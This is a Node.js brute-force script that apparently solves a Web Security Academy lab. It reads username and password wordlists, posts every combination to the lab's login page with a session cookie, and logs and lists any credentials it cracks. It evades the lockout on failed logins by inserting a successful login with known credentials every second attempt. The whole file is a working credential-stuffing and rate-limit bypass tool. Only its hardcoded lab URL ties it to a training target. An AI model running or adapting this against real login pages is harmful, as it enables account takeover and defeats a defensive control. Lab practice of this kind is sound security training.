import { readFile } from "node:fs/promises";
import { styleText } from "node:util";

const [
  usernamesWordlistPath,
  passwordsWordlistPath,
  labSubdomain,
  sessionCookie,
] = process.argv.slice(2);

const validUsername = "wiener";
const validPassword = "peter";

const requestTimeoutMs = 15_000;
const baseUrl = `https://${labSubdomain}.web-security-academy.net/login`;

if (!usernamesWordlistPath) {
  console.error(styleText("red", "Missing usernames wordlist"));
  console.error(
    styleText(
      "red",
      "Usage: node index.js <usernames-wordlist-path> <passwords-wordlist-path> <lab-subdomain> <session-cookie>",
    ),
  );
  process.exit(1);
}

if (!passwordsWordlistPath) {
  console.error(styleText("red", "Missing passwords wordlist"));
  console.error(
    styleText(
      "red",
      "Usage: node index.js <usernames-wordlist-path> <passwords-wordlist-path> <lab-subdomain> <session-cookie>",
    ),
  );
  process.exit(1);
}

if (!labSubdomain) {
  console.error(styleText("red", "Missing lab subdomain"));
  process.exit(1);
}

if (!/^[a-z0-9-]+$/i.test(labSubdomain)) {
  console.error(styleText("red", "Invalid lab subdomain"));
  process.exit(1);
}

if (!sessionCookie) {
  console.error(styleText("red", "Missing session cookie"));
  process.exit(1);
}

let usernamesFile;
let passwordsFile;

try {
  [usernamesFile, passwordsFile] = await Promise.all([
    readFile(usernamesWordlistPath, "utf8"),
    readFile(passwordsWordlistPath, "utf8"),
  ]);
} catch (error) {
  console.error(styleText("red", "Failed to read wordlist files."));
  console.error(styleText("gray", error.message));
  process.exit(1);
}

const usernamesList = [
  ...new Set(
    usernamesFile
      .split(/\r?\n/)
      .map((line) => line.trim())
      .filter(Boolean),
  ),
];

const passwordsList = [
  ...new Set(
    passwordsFile
      .split(/\r?\n/)
      .map((line) => line.trim())
      .filter(Boolean),
  ),
];

if (usernamesList.length === 0) {
  console.error(styleText("red", "Usernames wordlist is empty"));
  process.exit(1);
}

if (passwordsList.length === 0) {
  console.error(styleText("red", "Passwords wordlist is empty"));
  process.exit(1);
}

console.log(
  "usernames list: " + styleText("green", String(usernamesList.length)),
);
console.log(
  "passwords list: " + styleText("green", String(passwordsList.length)),
);

// console.log(usernamesList);
// console.log(passwordsList);

let attemptsTillRateLimit = 1; // start with a valid login in case you did some attempts manually
let attemptNr = 0;
const crackedCredentials = [];

const requestOptions = {
  method: "POST",
  headers: { Cookie: `session=${sessionCookie}` },
  redirect: "manual",
};

for (const username of usernamesList) {
  for (const password of passwordsList) {
    attemptsTillRateLimit -= 1;
    attemptNr += 1;

    if (attemptsTillRateLimit < 1) {
      let response;
      let html;

      try {
        response = await fetch(baseUrl, {
          ...requestOptions,
          body: new URLSearchParams({
            username: validUsername,
            password: validPassword,
          }),
          signal: AbortSignal.timeout(requestTimeoutMs),
        });

        html = await response.text();
      } catch (error) {
        console.error(styleText("red", "Request failed."));
        console.error(styleText("gray", error.message));
        process.exit(1);
      }
      if (
        response.status === 302 &&
        response.headers.get("location")?.startsWith("/my-account")
      ) {
        console.log(styleText("green", "Rate limit reset."));
      } else if (
        response.status === 429 ||
        html.includes("You have made too many incorrect login attempts.")
      ) {
        console.log(styleText("red", "Rate limited."));

        console.log("Stopping.");
        process.exit(1);
      } else if (html.includes("Invalid username")) {
        console.log(styleText("red", "Invalid username."));

        console.log("This needs to be valid credentials. Stopping.");
        process.exit(1);
      } else if (html.includes("Incorrect password")) {
        console.log(styleText("red", "Wrong password."));

        console.log("This needs to be valid credentials. Stopping.");
        process.exit(1);
      } else {
        console.log(styleText("red", "Non-expected HTML."));

        console.log(html);

        console.log(styleText("red", "Stopping."));
        process.exit(1);
      }

      attemptsTillRateLimit = 2;
    }

    console.log(
      "Attempt #" +
        attemptNr +
        " | " +
        styleText("blue", username) +
        " | " +
        styleText("blue", password),
    );

    let response;
    let html;

    try {
      response = await fetch(baseUrl, {
        ...requestOptions,
        body: new URLSearchParams({ username, password }),
        signal: AbortSignal.timeout(requestTimeoutMs),
      });

      html = await response.text();
    } catch (error) {
      console.error(styleText("red", "Request failed."));
      console.error(styleText("gray", error.message));
      process.exit(1);
    }

    if (
      response.status === 302 &&
      response.headers.get("location")?.startsWith("/my-account")
    ) {
      console.log(
        styleText("yellow", "======================================="),
      );
      console.log("");
      console.log(
        styleText("yellow", "Cracked!") +
          " | " +
          styleText("yellow", username) +
          " | " +
          styleText("yellow", password),
      );
      console.log("");
      console.log(
        styleText("yellow", "======================================="),
      );

      crackedCredentials.push({ username, password });
    } else if (
      response.status === 429 ||
      html.includes("You have made too many incorrect login attempts.")
    ) {
      console.log(styleText("gray", "Rate limited."));

      console.log("Stopping.");
      process.exit(1);
    } else if (html.includes("Invalid username")) {
      console.log(styleText("red", "Invalid username."));

      console.log("Skipping username.");
      break;
    } else if (html.includes("Incorrect password")) {
      console.log(styleText("red", "Wrong password."));
    } else {
      console.log(styleText("red", "Non-expected HTML."));

      console.log(html);

      console.log(styleText("red", "Stopping."));
      process.exit(1);
    }
  }
}

console.log("=======================================");
console.log("\n" + styleText("bold", "                THE END!") + "\n");
console.log(
  `Cracked entries: ${styleText("yellow", String(crackedCredentials.length))}\n`,
);

crackedCredentials.forEach(({ username, password }) => {
  console.log(
    `${styleText("yellow", username)} | ${styleText("yellow", password)}`,
  );
});

console.log("\n=======================================");
